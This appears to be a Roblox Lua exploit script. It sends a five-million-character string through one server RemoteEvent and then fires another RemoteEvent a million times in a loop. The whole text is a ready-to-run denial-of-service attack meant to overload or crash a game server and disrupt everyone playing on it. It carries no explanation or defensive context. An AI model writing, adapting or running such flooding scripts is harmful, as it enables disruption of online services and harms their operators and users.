local RS = game:GetService("ReplicatedStorage")
local Event1 = RS:WaitForChild("DataEvents"):WaitForChild("UpdateTexturesChoice")
    Event1:FireServer(("Capaz"):rep(1e6))

    task.wait()

    local Event = RS:WaitForChild("DataEvents"):WaitForChild("DataRemoteEvent")
    Event:FireServer(("a"):rep(1))

    for i = 1, 1e6 do
        Event:FireServer()
    end
